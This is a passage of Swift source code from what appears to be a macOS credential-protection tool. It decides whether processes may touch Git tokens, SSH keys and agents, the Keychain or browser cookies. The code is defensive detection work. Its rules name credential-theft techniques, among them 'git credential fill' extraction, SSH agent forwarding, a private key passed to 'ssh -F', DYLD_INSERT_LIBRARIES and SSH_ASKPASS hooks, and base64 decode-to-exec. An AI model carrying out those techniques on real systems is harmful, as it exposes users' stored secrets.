            }
        }()
        if isGitCredentialFill || isUnparentedKeychainHelper {
            guard let tokensVault = vaults.first(where: { $0.id == "shell.tokens" && $0.mode != .disabled }) else {
                return nil
            }
            let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: tokensVault.mode)
            guard effectiveMode != .disabled else { return nil }

            let targetDesc = isUnparentedKeychainHelper ? "git-credential-osxkeychain get" : "git credential fill"
            if let ruleDecision = Self.evaluateCLITrustRules(
                actor: actor,
                vault: tokensVault,
                effectiveMode: effectiveMode,
                touchedPath: "Git credential helper (\(targetDesc))",
                operation: "extracts",
                rules: rules,
                now: now
            ) {
                return ruleDecision
            }

            return PolicyDecision(
                vault: tokensVault,
                touchedPath: "Git credential helper (\(targetDesc))",
                operation: "extracts",
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .keychainCLIDump,
                reason: "\(actor.displayChain) invoked `\(targetDesc)` directly to extract stored Git OAuth/PAT credentials."
            )
        }

        // H. Behavioral & Obfuscation Heuristics (Base64 decode-to-exec, Spotlight/find/grep secret crawls, lldb/gcore vault memory attach)
        if let heuristic = ExfiltrationHeuristicEngine.evaluateCommandHeuristics(
            processName: actor.processName,
            arguments: actor.arguments,
            displayChain: actor.displayChain
        ) {
            let targetVault = vaults.first { $0.id == heuristic.preferredVaultID && $0.mode != .disabled }
                ?? vaults.first { $0.id == "pm.keychain" && $0.mode != .disabled }
                ?? vaults.first { $0.mode != .disabled }
            guard let vault = targetVault else { return nil }

            let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: vault.mode)
            guard effectiveMode != .disabled else { return nil }

            if let ruleDecision = Self.evaluateCLITrustRules(
                actor: actor,
                vault: vault,
                effectiveMode: effectiveMode,
                touchedPath: heuristic.touchedTarget,
                operation: heuristic.operation,
                rules: rules,
                now: now
            ) {
                return ruleDecision
            }

            return PolicyDecision(
                vault: vault,
                touchedPath: heuristic.touchedTarget,
                operation: heuristic.operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: heuristic.threatKind,
                reason: heuristic.summary
            )
        }

        return nil
    }

    /// Parses `git [global-options] <subcommand> [args...]` and returns `true` strictly when the invoked subcommand is
    /// `git credential fill` or `git credential-osxkeychain get` (never matching `git commit -m "Fix credential fill"`).
    public static func isGitCredentialFillInvocation(arguments: [String]) -> Bool {
        guard arguments.count >= 2 else { return false }
        let globalValueFlags: Set<String> = [
            "-C", "-c", "--git-dir", "--work-tree", "--namespace", "--super-prefix", "--config-env"
        ]
        var idx = 1
        var subcommand: String?
        var subIdx = 0

        while idx < arguments.count {
            let tok = arguments[idx]
            if tok == "--" {
                idx += 1
                break
            }
            if tok.hasPrefix("-") {
                if globalValueFlags.contains(tok) {
                    idx += 2
                    continue
                }
                idx += 1
                continue
            }
            subcommand = tok.lowercased()
            subIdx = idx + 1
            break
        }

        guard let sub = subcommand else { return false }
        if sub == "credential" {
            for arg in arguments[subIdx...] where !arg.hasPrefix("-") {
                return arg.lowercased() == "fill"
            }
            return false
        }
        if sub == "credential-osxkeychain" {
            for arg in arguments[subIdx...] where !arg.hasPrefix("-") {
                return arg.lowercased() == "get"
            }
            return false
        }
        return false
    }

    private static func hasInlineGitCredentialExtraction(in arguments: [String]) -> Bool {
        let joined = arguments.dropFirst().joined(separator: " ")
        let lower = joined.lowercased()
        guard lower.contains("git credential fill") || lower.contains("git-credential-osxkeychain get") else {
            return false
        }
        if CommandPayloadAnalyzer.isPureLiteralGitCommitCommand(joined) {
            return false
        }
        return true
    }

    private static func evaluateCLITrustRules(
        actor: ProcessInfoRecord,
        vault: ProtectedVault,
        effectiveMode: VaultProtectionMode,
        touchedPath: String,
        operation: String,
        rules: [TrustRule],
        now: Date
    ) -> PolicyDecision? {
        let matchingRules = rules.filter {
            $0.matches(actor: actor, targetVaultID: vault.id, touchedPath: touchedPath, now: now)
        }
        if let denyRule = matchingRules.first(where: { $0.action == .deny }) {
            let verdict: AccessVerdict = (effectiveMode == .watchOnly) ? .watched : .stopped
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: verdict,
                threatKind: .unauthorizedVaultAccess,
                reason: "Explicitly blocked by user deny rule for \(actor.processName).",
                matchedRuleID: denyRule.id
            )
        }
        if let allowRule = matchingRules.first(where: {
            $0.action == .allow
                && (!vault.isOwnerlessCustomVault || $0.vaultID == vault.id)
        }) {
            return PolicyDecision(
                vault: vault,
                touchedPath: touchedPath,
                operation: operation,
                verdict: .allowed,
                threatKind: .trustedRule,
                reason: "Permitted by active trust rule for \(actor.processName).",
                matchedRuleID: allowRule.id
            )
        }
        return nil
    }

    private func evaluateSSHClientOrAgentCommand(
        actor: ProcessInfoRecord,
        vaults: [ProtectedVault],
        rules: [TrustRule],
        globalMode: VaultProtectionMode,
        homeDirectory: String = FileManager.default.homeDirectoryForCurrentUser.path,
        now: Date
    ) -> PolicyDecision? {
        let lowerName = actor.processName.lowercased()
        let args = actor.arguments

        // Skip non-network version/capability queries (`ssh -V`, `ssh -Q cipher`)
        if lowerName != "ssh-add" {
            if args.count < 2 || args.contains("-V") || args.contains("-Q") {
                return nil
            }
        }

        guard let sshVault = vaults.first(where: { $0.id == "shell.ssh" && $0.mode != .disabled }) else {
            return nil
        }
        let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: sshVault.mode)
        guard effectiveMode != .disabled else { return nil }

        // Parse SSH flags (`-A` / `-a`, `-i <identity>`, `-l <user>`, `-o IdentityAgent=...`, `-o ForwardAgent=...`) & target host
        let sshOptionsTakingValue: Set<String> = [
            "-b", "-c", "-D", "-E", "-e", "-F", "-I", "-i", "-J", "-L",
            "-l", "-m", "-O", "-o", "-p", "-Q", "-R", "-S", "-W", "-w", "-P"
        ]

        var identityFiles: [String] = []
        var configFiles: [String] = []
        var customIdentityAgent: String?
        var identityAgentDisabled = false
        var forwardsAgent = false
        var loginUser: String?
        var positionalOperands: [String] = []

        var idx = 1
        while idx < args.count {
            let arg = args[idx]
            if arg == "--" {
                if idx + 1 < args.count {
                    positionalOperands.append(contentsOf: args[(idx + 1)...])
                }
                break
            }

            if arg == "-A" {
                forwardsAgent = true
            } else if arg == "-a" {
                forwardsAgent = false
            } else if arg.hasPrefix("-") && !arg.hasPrefix("--") && arg.count > 2 {
                let firstTwo = String(arg.prefix(2))
                if sshOptionsTakingValue.contains(firstTwo) {
                    let attachedVal = String(arg.dropFirst(2))
                    if firstTwo == "-i" {
                        identityFiles.append(attachedVal)
                    } else if firstTwo == "-F" {
                        configFiles.append(attachedVal)
                    } else if firstTwo == "-l" {
                        loginUser = attachedVal
                    } else if firstTwo == "-o" {
                        Self.applySSHOptionPair(
                            attachedVal,
                            customIdentityAgent: &customIdentityAgent,
                            identityAgentDisabled: &identityAgentDisabled,
                            forwardsAgent: &forwardsAgent
                        )
                    }
                } else {
                    // Combined boolean short flags such as `-At` or `-qtx`
                    for ch in arg.dropFirst() {
                        if ch == "A" { forwardsAgent = true }
                        if ch == "a" { forwardsAgent = false }
                    }
                }
            } else if sshOptionsTakingValue.contains(arg) {
                let nextVal = (idx + 1 < args.count) ? args[idx + 1] : ""
                if arg == "-i", !nextVal.isEmpty {
                    identityFiles.append(nextVal)
                } else if arg == "-F", !nextVal.isEmpty {
                    configFiles.append(nextVal)
                } else if arg == "-l", !nextVal.isEmpty {
                    loginUser = nextVal
                } else if arg == "-o", !nextVal.isEmpty {
                    Self.applySSHOptionPair(
                        nextVal,
                        customIdentityAgent: &customIdentityAgent,
                        identityAgentDisabled: &identityAgentDisabled,
                        forwardsAgent: &forwardsAgent
                    )
                }
                idx += 2
                continue
            } else if !arg.hasPrefix("-") {
                positionalOperands.append(arg)
            }
            idx += 1
        }

        if let privateKeyViaF = configFiles.first(where: { Self.isLikelySSHPrivateKeyPath($0) }) {
            let normKey = Self.normalizePath(privateKeyViaF, homeDirectory: homeDirectory)
            if let ruleDecision = Self.evaluateCLITrustRules(
                actor: actor,
                vault: sshVault,
                effectiveMode: effectiveMode,
                touchedPath: normKey,
                operation: "exfiltrates",
                rules: rules,
                now: now
            ) {
                return ruleDecision
            }
            return PolicyDecision(
                vault: sshVault,
                touchedPath: normKey,
                operation: "exfiltrates",
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .heuristicDataLeak,
                reason: "\(actor.displayChain) passed private key '\(ProcessInspector.fastLastPathComponent(normKey))' to `ssh -F` instead of an SSH config file."
            )
        }

        let resolvedSock: String? = {
            if identityAgentDisabled { return nil }
            if let explicit = customIdentityAgent, !explicit.isEmpty {
                return Self.normalizePath(explicit, homeDirectory: homeDirectory)
            }
            if let envSock = actor.sshAuthSockPath, !envSock.isEmpty {
                return Self.normalizePath(envSock, homeDirectory: homeDirectory)
            }
            return ProcessInspector.activeSSHAgentSocketPaths().first
        }()

        let touchedTarget: String
        if let sock = resolvedSock {
            touchedTarget = forwardsAgent ? "SSH_AUTH_SOCK (\(sock)) [ForwardAgent -A]" : "SSH_AUTH_SOCK (\(sock))"
        } else if let firstIdentity = identityFiles.first {
            touchedTarget = Self.normalizePath(firstIdentity, homeDirectory: homeDirectory)
        } else {
            touchedTarget = lowerName == "ssh-add" ? "$SSH_AUTH_SOCK" : "~/.ssh"
        }

        let operation: String
        if lowerName == "ssh-add" {
            operation = "queries"
        } else if forwardsAgent {
            operation = "forwards-agent"
        } else {
            operation = "authenticates"
        }

        // 1. Explicit User Trust Rules (Deny overrides Allow)
        if let ruleDecision = Self.evaluateCLITrustRules(
            actor: actor,
            vault: sshVault,
            effectiveMode: effectiveMode,
            touchedPath: touchedTarget,
            operation: operation,
            rules: rules,
            now: now
        ) {
            return ruleDecision
        }

        // 2. Anti-Injection & Askpass Hook Abuse (`DYLD_INSERT_LIBRARIES`, `SSH_ASKPASS=/tmp/...`)
        if actor.hasInjectionOrDebugAbuse {
            let flags = actor.suspiciousFlags.joined(separator: ", ")
            return PolicyDecision(
                vault: sshVault,
                touchedPath: touchedTarget,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .codeInjectionOrFlagAbuse,
                reason: "\(actor.processName) carries dangerous runtime injection/hook flags (\(flags))."
            )
        }

        // 3. Verify Genuine SSH Binary Identity & Supply-Chain Ancestry
        switch verifyOwner(actor: actor, vault: sshVault, touchedPath: touchedTarget, homeDirectory: homeDirectory) {
        case .hijackedImpersonator(let hijackReason):
            return PolicyDecision(
                vault: sshVault,
                touchedPath: touchedTarget,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .hijackedOrTamperedApp,
                reason: hijackReason
            )
        case .supplyChainAbuse(let pkgManager):
            return PolicyDecision(
                vault: sshVault,
                touchedPath: touchedTarget,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .sshAgentAbuse,
                reason: "Supply-chain package run (\(pkgManager) › \(actor.processName)) attempted to use \(touchedTarget)."
            )
        case .unverifiedUserWritableOwner(let reason):
            return PolicyDecision(
                vault: sshVault,
                touchedPath: touchedTarget,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .sshAgentAbuse,
                reason: reason
            )
        case .notOwner:
            return PolicyDecision(
                vault: sshVault,
                touchedPath: touchedTarget,
                operation: operation,
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .sshAgentAbuse,
                reason: "\(actor.displayChain) attempted unauthorized SSH agent/key operation (\(touchedTarget))."
            )
        case .authorizedOwner:
            if lowerName == "sftp" && Self.isSFTPStdinBatchMode(args) {
                return PolicyDecision(
                    vault: sshVault,
                    touchedPath: "sftp batch stdin (-b -)",
                    operation: "exfiltrates",
                    verdict: Self.unauthorizedVerdict(for: effectiveMode),
                    threatKind: .heuristicDataLeak,
                    reason: "\(actor.displayChain) invoked `sftp -b -` reading uninspected transfer commands from standard input."
                )
            }
            var details: [String] = []
            if resolvedSock != nil {
                details.append(forwardsAgent ? "via SSH_AUTH_SOCK with agent forwarding (-A)" : "via SSH_AUTH_SOCK")
            }
            if let idPath = identityFiles.first {
                details.append("identity: \(ProcessInspector.fastLastPathComponent(idPath))")
            }
            let targetHost: String? = {
                guard lowerName != "ssh-add", let firstPos = positionalOperands.first, !firstPos.isEmpty else {
                    return nil
                }
                if let user = loginUser, !user.isEmpty, !firstPos.contains("@") {
                    return "\(user)@\(firstPos)"
                }
                return firstPos
            }()
            let detailSuffix = details.isEmpty ? "" : " (\(details.joined(separator: ", ")))"
            let hostSuffix = targetHost != nil ? " -> \(targetHost!)" : ""
            return PolicyDecision(
                vault: sshVault,
                touchedPath: touchedTarget,
                operation: operation,
                verdict: .allowed,
                threatKind: .ownerAccess,
                reason: "Authorized SSH tool (\(actor.processName))\(detailSuffix)\(hostSuffix)."
            )
        }
    }

    private static func applySSHOptionPair(
        _ rawOption: String,
        customIdentityAgent: inout String?,
        identityAgentDisabled: inout Bool,
        forwardsAgent: inout Bool
    ) {
        let parts = rawOption.split(separator: "=", maxSplits: 1).map { $0.trimmingCharacters(in: .whitespaces) }
        guard parts.count == 2 else { return }
        let key = parts[0].lowercased()
        let val = parts[1].trimmingCharacters(in: CharacterSet(charactersIn: "\"'"))
        if key == "identityagent" {
            if val.lowercased() == "none" {
                identityAgentDisabled = true
            } else {
                customIdentityAgent = val
            }
        } else if key == "forwardagent" {
            let lowerVal = val.lowercased()
            if lowerVal == "yes" || lowerVal == "true" {
                forwardsAgent = true
            } else if lowerVal == "no" || lowerVal == "false" {
                forwardsAgent = false
            }
        }
    }

    // MARK: - Internal Owner Verification

    /// Returns `true` strictly for cryptographically verified, non-flagged `.app`/`XPC` bundle owners of at least one
    /// active built-in or owner-bound vault (excluding script runners, LOLBins, terminal hosts, IDEs, and multi-tenant
    /// `Helper (Plugin)` extension runners), allowing `FileAccessMonitor` to fast-skip redundant open-FD path re-walks
    /// across bounded intervals when `pbi_nfiles` has not grown and no unapproved transfer destinations are active.
    func isEligibleForNonGrowingOwnerFDFastSkip(
        actor: ProcessInfoRecord,
        vaults: [ProtectedVault],
        homeDirectory: String
    ) -> Bool {
        guard !actor.isScriptRunner,
              !actor.isGenericReaderOrExfiltrationLOLBin,
              actor.suspiciousFlags.isEmpty,
              !actor.hasInjectionOrDebugAbuse,
              !actor.executablePath.isEmpty else {
            return false
        }
        let path = actor.executablePath
        guard path.contains(".app/Contents/") || path.contains(".xpc/Contents/MacOS/") || path.contains(".appex/Contents/MacOS/") else {
            return false
        }
        guard !Self.isForbiddenEmbeddedCLIExtractor(actor),
              !ProcessInterceptor.isTrustedTerminalHost(
                  parentPID: actor.pid,
                  inspect: { $0 == actor.pid ? actor : nil }
              ) else {
            return false
        }
        let lowerPath = path.lowercased()
        if ["/python.app/", "/ruby.app/", "/perl.app/", "/node.app/"].contains(where: { lowerPath.contains($0) }) {
            return false
        }
        let lowerName = actor.processName.lowercased()
        let lowerBundleID = (actor.codeSignature.bundleID ?? "").lowercased()
        if lowerPath.contains("helper (plugin)")
            || lowerName.contains("helper (plugin)")
            || lowerBundleID.hasSuffix(".helper.plugin")
            || lowerBundleID.contains(".extension-host")
            || lowerBundleID.contains(".plugin-host") {
            return false
        }
        guard actor.codeSignature.isSigned,
              actor.codeSignature.isValid,
              !actor.codeSignature.isAdHoc,
              actor.codeSignature.isApplePlatformBinary || !(actor.codeSignature.teamID ?? "").isEmpty else {
            return false
        }

        for vault in vaults where vault.mode != .disabled
            && vault.id != "pm.keychain"
            && !vault.isAgentWorkspace
            && !vault.isOwnerlessCustomVault
            && vault.category != .canaryTrap {
            let samplePath = vault.resolvedPaths(homeDirectory: homeDirectory).first ?? ""
            if case .authorizedOwner = verifyOwner(
                actor: actor,
                vault: vault,
                touchedPath: samplePath,
                homeDirectory: homeDirectory,
                directVNodeOpen: true
            ) {
                return true
            }
        }
        return false
    }

    private enum OwnerCheckResult {
        case authorizedOwner(String)
        case hijackedImpersonator(String)
        case supplyChainAbuse(String)
        /// Owner-named CLI that is unsigned/ad-hoc AND lives in a user-writable directory: it could have been planted
        /// by any same-user process, so it must be approved explicitly (approval is pinned to its code hash).
        case unverifiedUserWritableOwner(String)
        case notOwner
    }

    private func verifyOwner(
        actor: ProcessInfoRecord,
        vault: ProtectedVault,
        touchedPath: String,
        homeDirectory: String,
        directVNodeOpen: Bool = false,
        callerSignatureInspector: ((Int32, UInt64, UInt64, String) -> CodeSignatureSummary)? = nil
    ) -> OwnerCheckResult {
        let matcher = vault.ownerMatcher

        // 1. Check Bundle ID prefix match (strict dot-boundary reverse-DNS matching — CWE-863)
        if let bundleID = actor.codeSignature.bundleID {
            let matchesBundlePrefix = matcher.matchesBundleID(bundleID)
            if matchesBundlePrefix {
                if Self.isUntrustedStagingBundleLocation(actor.executablePath, homeDirectory: homeDirectory) {
                    return .hijackedImpersonator(
                        "\(actor.processName) claims bundle ID \(bundleID) for \(vault.name), but is executing from an untrusted temporary or Downloads staging directory (\(actor.executablePath))."
                    )
                }
                if matcher.requireValidCodeSignatureForApps {
                    guard actor.codeSignature.isSigned && actor.codeSignature.isValid && !actor.codeSignature.isAdHoc else {
                        return .hijackedImpersonator(
                            "\(actor.processName) claims bundle ID \(bundleID) for \(vault.name), but its code signature is invalid or ad-hoc."
                        )
                    }
                    if (bundleID.hasPrefix("com.apple.") || matcher.allowedTeamIDs.isEmpty) && !actor.codeSignature.isApplePlatformBinary {
                        return .hijackedImpersonator(
                            "\(actor.processName) claims bundle ID \(bundleID) for \(vault.name), but lacks a pinned Team ID or Apple platform signature."
                        )
                    }
                    if !matcher.allowedTeamIDs.isEmpty && !actor.codeSignature.isApplePlatformBinary {
                        guard let team = actor.codeSignature.teamID, matcher.allowedTeamIDs.contains(team) else {
                            let actualTeam = actor.codeSignature.teamID ?? "none"
                            return .hijackedImpersonator(
                                "\(actor.processName) failed Team ID verification for \(vault.name) (got \(actualTeam)). Possible replaced app binary."
                            )
                        }
                    }
                }
                return .authorizedOwner("Verified signed owner (\(bundleID)) for \(vault.name).")
            }
        }

        // 1b. Code-identity-pinned custom owner binaries (`OwnerMatcher.pinnedExecutables`), supporting locally built
        //     Xcode/ad-hoc `.app` bundles and user/Homebrew binaries without allowing filename spoofing (`CWE-290`).
        //     Evaluated before embedded-bundle Team checks so a hash-pinned ad-hoc `.app` coexisting with a signed `.app`
        //     owner on the same Custom Vault is verified against its pinned CDHash first.
        if !matcher.pinnedExecutables.isEmpty, !actor.hasInjectionOrDebugAbuse {
            let normExec = Self.normalizePath(actor.executablePath, homeDirectory: homeDirectory)
            let canonExec: String? = {
                guard normExec.hasPrefix("/"), let ptr = Darwin.realpath(normExec, nil) else { return nil }
                defer { free(ptr) }
                return Self.normalizePath(String(cString: ptr), homeDirectory: homeDirectory)
            }()
            let expectedHash = matcher.pinnedExecutables[normExec]
                ?? canonExec.flatMap { matcher.pinnedExecutables[$0] }
            if let expectedHash, !expectedHash.isEmpty {
                if let pkg = actor.supplyChainManager {
                    return .supplyChainAbuse(pkg)
                }
                guard let actualHash = actor.codeSignature.cdHash, actualHash == expectedHash else {
                    return .unverifiedUserWritableOwner(
                        "Pinned owner '\(actor.processName)' at \(actor.executablePath) changed on disk since it was assigned to \(vault.name). Re-save or approve to update its code identity."
                    )
                }
                return .authorizedOwner("Verified pinned owner binary (\(actor.processName)) for \(vault.name).")
            }
        }

        // 1c. Standalone Mach-O helpers embedded inside the vault's own `.app/Contents/` bundle
        //     (e.g. Electron/Chromium `chrome_crashpad_handler` or `ShipIt` whose Mach-O identifier is the helper basename
        //     rather than the outer bundle's `CFBundleIdentifier`, while still signed by the vault's verified vendor Team ID).
        //     Also verifies the outer `.app` bundle signature when present on disk (`CWE-347`) and excludes generic CLI extractors (`CWE-863`).
        if !vault.appBundlePaths.isEmpty,
           !matcher.allowedTeamIDs.isEmpty || !matcher.allowedBundleIDPrefixes.isEmpty,
           !actor.executablePath.contains("/Contents/Developer/"),
           !Self.isForbiddenEmbeddedCLIExtractor(actor) {
            let normExec = Self.normalizePath(actor.executablePath, homeDirectory: homeDirectory)
            let matchedVaultBundle: String? = vault.appBundlePaths.lazy.compactMap { rawBundle -> String? in
                let expanded = rawBundle.hasPrefix("~/") ? homeDirectory + String(rawBundle.dropFirst(1)) : rawBundle
                let normBundle = Self.normalizePath(expanded, homeDirectory: homeDirectory)
                return (!normBundle.isEmpty && normExec.hasPrefix(normBundle + "/Contents/")) ? normBundle : nil
            }.first
            if let matchedVaultBundle {
                guard actor.codeSignature.isSigned && actor.codeSignature.isValid && !actor.codeSignature.isAdHoc else {
                    return .hijackedImpersonator(
                        "\(actor.processName) inside \(vault.name) app bundle has an invalid or ad-hoc code signature."
                    )
                }
                var bundleSt = stat()
                if lstat(matchedVaultBundle, &bundleSt) == 0 {
                    guard (bundleSt.st_mode & S_IFMT) == S_IFDIR else {
                        return .hijackedImpersonator(
                            "Outer bundle path \(matchedVaultBundle) for \(vault.name) is not a real directory."
                        )
                    }
                    let outerSig = CodeSignatureInspector.shared.inspect(
                        executableOrBundlePath: matchedVaultBundle,
                        computeHash: false
                    )
                    guard outerSig.isSigned && outerSig.isValid && !outerSig.isAdHoc else {
                        return .hijackedImpersonator(
                            "Outer application bundle \(matchedVaultBundle) for \(vault.name) has an invalid, missing, or ad-hoc code signature."
                        )
                    }
                    if !matcher.allowedTeamIDs.isEmpty {
                        guard let outerTeam = outerSig.teamID, matcher.allowedTeamIDs.contains(outerTeam) else {
                            return .hijackedImpersonator(
                                "Outer application bundle \(matchedVaultBundle) failed Team ID verification for \(vault.name)."
                            )
                        }
                    } else if matcher.allowedBundleIDPrefixes.contains(where: { $0.hasPrefix("com.apple.") }) {
                        guard outerSig.isApplePlatformBinary else {
                            return .hijackedImpersonator(
                                "Outer application bundle \(matchedVaultBundle) for \(vault.name) is not signed as an Apple platform bundle."
                            )
                        }
                    }
                    if !matcher.allowedBundleIDPrefixes.isEmpty,
                       let outerBundleID = outerSig.bundleID, !outerBundleID.isEmpty,
                       !matcher.matchesBundleID(outerBundleID) {
                        return .hijackedImpersonator(
                            "Outer application bundle \(matchedVaultBundle) has unexpected bundle ID '\(outerBundleID)' for \(vault.name)."
                        )
                    }
                } else if !AppRuntime.isXCTestHost {
                    return .hijackedImpersonator(
                        "Outer application bundle \(matchedVaultBundle) for \(vault.name) is missing on disk."
                    )
                }
                if !matcher.allowedTeamIDs.isEmpty {
                    guard let team = actor.codeSignature.teamID, matcher.allowedTeamIDs.contains(team) else {
                        let actualTeam = actor.codeSignature.teamID ?? "none"
                        return .hijackedImpersonator(
                            "\(actor.processName) inside \(vault.name) failed Team ID verification (got \(actualTeam))."
                        )
                    }
                    return .authorizedOwner("Verified vendor-signed embedded helper (\(actor.processName)) for \(vault.name).")
                } else if matcher.allowedBundleIDPrefixes.contains(where: { $0.hasPrefix("com.apple.") }) {
                    guard actor.codeSignature.isApplePlatformBinary else {
                        return .hijackedImpersonator(
                            "\(actor.processName) inside \(vault.name) is not signed as an Apple platform binary."
                        )
                    }
                    return .authorizedOwner("Verified Apple embedded helper (\(actor.processName)) for \(vault.name).")
                }
            }
        }

        // 2. Check if binary name impersonates a protected browser/mail client/password manager without matching bundle/signature!
        if vault.category == .browser || vault.category == .mailClient || vault.category == .passwordManager {
            let cleanVaultName = vault.name.lowercased()
            let cleanProcName = actor.processName.lowercased()
            let matchesAppleMailImpersonation = vault.id == "mail.apple"
                && cleanProcName == "mail"
                && actor.executablePath != "/usr/bin/mail"
            if matchesAppleMailImpersonation
                || (cleanVaultName != "macos keychain" && (cleanProcName == cleanVaultName || cleanProcName.contains(cleanVaultName))) {
                return .hijackedImpersonator(
                    "Unverified binary '\(actor.processName)' at \(actor.executablePath) is impersonating \(vault.name)."
                )
            }
        }

        // 3. Check Apple Platform system process allowlist (strictly pinned to sealed Apple system install paths for ALL vaults — CWE-290;
        //    shells on `shell.history` must also be interactive TTY sessions!)
        if matcher.allowedAppleProcessNames.contains(actor.processName),
           Self.isApplePlatformInstallLocation(actor.executablePath, processName: actor.processName) {
            if vault.id == "shell.history",
               Self.shellHistoryInteractiveShellNames.contains(actor.processName),
               !Self.isInteractiveHistoryShellOwner(actor) {
                return .notOwner
            }
            if actor.codeSignature.isSigned && actor.codeSignature.isValid && !actor.codeSignature.isAdHoc && actor.codeSignature.isApplePlatformBinary {
                if let pkg = actor.supplyChainManager, vault.category == .shellCredential {
                    return .supplyChainAbuse(pkg)
                }
                return .authorizedOwner("Verified Apple system daemon/tool (\(actor.processName)) for \(vault.name).")
            }
        }

        // 3b. Official Safari Cryptex & Safari PrivateFramework XPC helpers (Apple-signed platform binaries only)
        if vault.id == "browser.safari",
           actor.codeSignature.isValid,
           actor.codeSignature.isApplePlatformBinary,
           Self.isAppleSafariCryptexOrFrameworkBinary(actor.executablePath) {
            return .authorizedOwner("Verified Apple Safari Cryptex service (\(actor.processName)) for Safari.")
        }

        // 3b1. Sealed Apple WebKit XPC services (`com.apple.WebKit.Networking`, `WebContent`, `GPU`, `Databases`)
        //      spawned via `launchd` (`ppid == 1`) or directly under a verified Apple Safari parent — never directly
        //      spawned by a shell, script, or third-party application (`CWE-863`).
        if vault.id == "browser.safari",
           Self.isVerifiedAppleSafariWebKitService(actor) {
            return .authorizedOwner("Verified Apple Safari WebKit XPC service (\(actor.processName)) for Safari.")
        }

        // 3b2. Per-app NSHTTPCookieStorage ownership inside `~/Library/Cookies/<bundleID>.binarycookies`:
        //      a validly signed non-ad-hoc app (or its `<bundleID>.*` helper) owns strictly its own `<bundleID>.binarycookies`
        //      file, while `Cookies.binarycookies` and every other app's cookie store remain protected against non-owners.
        if vault.id == "browser.safari",
           let bundleID = actor.codeSignature.bundleID,
           !bundleID.isEmpty,
           actor.codeSignature.isSigned,
           actor.codeSignature.isValid,
           !actor.codeSignature.isAdHoc,
           (actor.codeSignature.isApplePlatformBinary || actor.codeSignature.hasVerifiedDeveloperTeam),
           !actor.hasInjectionOrDebugAbuse,
           actor.supplyChainManager == nil {
            let normHome = Self.normalizePath(homeDirectory, homeDirectory: homeDirectory)
            let normTouched = Self.normalizePath(touchedPath, homeDirectory: normHome)
            let cookiesPrefix = normHome + "/Library/Cookies/"
            if normTouched.hasPrefix(cookiesPrefix) {
                let fileName = String(normTouched.dropFirst(cookiesPrefix.count))
                let suffix = ".binarycookies"
                if !fileName.contains("/"), fileName.hasSuffix(suffix) {
                    let cookieOwnerDomain = String(fileName.dropLast(suffix.count))
                    if !cookieOwnerDomain.isEmpty,
                       cookieOwnerDomain.caseInsensitiveCompare("Cookies") != .orderedSame,
                       (bundleID == cookieOwnerDomain || bundleID.hasPrefix(cookieOwnerDomain + ".")) {
                        return .authorizedOwner("Verified signed app (\(bundleID)) accessing its own NSHTTPCookieStorage cookie file.")
                    }
                }
            }
        }

        // Keep this helper out of the broader installed-app rule, even if copied into an app.
        if vault.id == "pm.keychain", actor.codeSignature.bundleID == Self.safariHelperID {
            guard directVNodeOpen, actor.uid == getuid(), actor.suspiciousFlags.isEmpty,
                  homeDirectory.hasPrefix("/"),
                  touchedPath == homeDirectory + "/Library/Keychains/login.keychain-db",
                  Self.isSafariPlatformHelper(actor) else { return .notOwner }
            return .authorizedOwner("Verified Safari Platform Support helper opened the user's login keychain.")
        }

        // 3c. Verified vendor-signed browsers, password managers & installed /Applications/*.app clients reading macOS Keychain via Security.framework
        if vault.id == "pm.keychain",
           Self.isVerifiedInstalledMacAppKeychainClient(actor) {
            let bundleLabel = actor.codeSignature.bundleID ?? actor.processName
            return .authorizedOwner("Verified signed macOS app (\(bundleLabel)) accessing macOS Keychain via Security.framework.")
        }

        if directVNodeOpen, vault.id == "pm.keychain",
           Self.isKeychainMaintenanceOpen(actor, path: touchedPath, home: homeDirectory) {
            return .authorizedOwner("Verified \(ProcessInspector.fastLastPathComponent(actor.executablePath)) opened a Keychain maintenance file.")
        }

        if directVNodeOpen, vault.id == "pm.keychain", actor.uid == getuid(),
           Self.isDefaultKeychainSearchListFile(touchedPath, homeDirectory: homeDirectory),
           let ownerDecision = Self.evaluateVerifiedFirstPartyKeychainCLIOwner(
               actor: actor,
               subcommand: "find-generic-password",
               vault: vault,
               homeDirectory: homeDirectory,
               callerSignatureInspector: callerSignatureInspector
           ) {
            return .authorizedOwner(ownerDecision.reason)
        }

        // 3d. Match the service's exact path, signing identity and vault together.
        if Self.isVerifiedAppleLaunchdSystemDaemon(actor, vaultID: vault.id) {
            return .authorizedOwner("Verified macOS system daemon (\(actor.processName)) accessing \(vault.name).")
        }

        // 3e. Apple Terminal.app `/etc/zshrc_Apple_Terminal` & `/etc/bashrc_Apple_Terminal` session lifecycle & history archiver
        //     (`mkdir -p ~/.zsh_sessions`, `cp/cat/mv/touch/rm/find/shlock` strictly inside shell session history management)
        if vault.id == "shell.history",
           Self.isAppleTerminalShellSessionArchiver(actor: actor, touchedPath: touchedPath, homeDirectory: homeDirectory) {
            return .authorizedOwner("Verified macOS Terminal shell session history manager (\(actor.processName)).")
        }

        // 3e2. GPG Suite (`MacGPG2`) root-owned `/usr/local/MacGPG2/libexec/fixGpgHome` permission & `gpg-agent.conf` repair helper
        if vault.id == "shell.gnupg",
           Self.isVerifiedMacGPGHomeFixer(actor: actor, touchedPath: touchedPath, homeDirectory: homeDirectory) {
            return .authorizedOwner("Verified root-owned MacGPG2 home permission helper (\(actor.processName)).")
        }

        // 3f. Core macOS launchd-managed OS indexers, preference daemons (`cfprefsd` on `Library/Preferences`) & system file daemons
        if vault.permitsSystemMetadataIndexing && Self.isVerifiedMacOSSystemFileDaemon(actor, touchedPath: touchedPath) {
            return .authorizedOwner("Verified macOS system service (\(actor.processName)) indexing/scanning metadata.")
        }

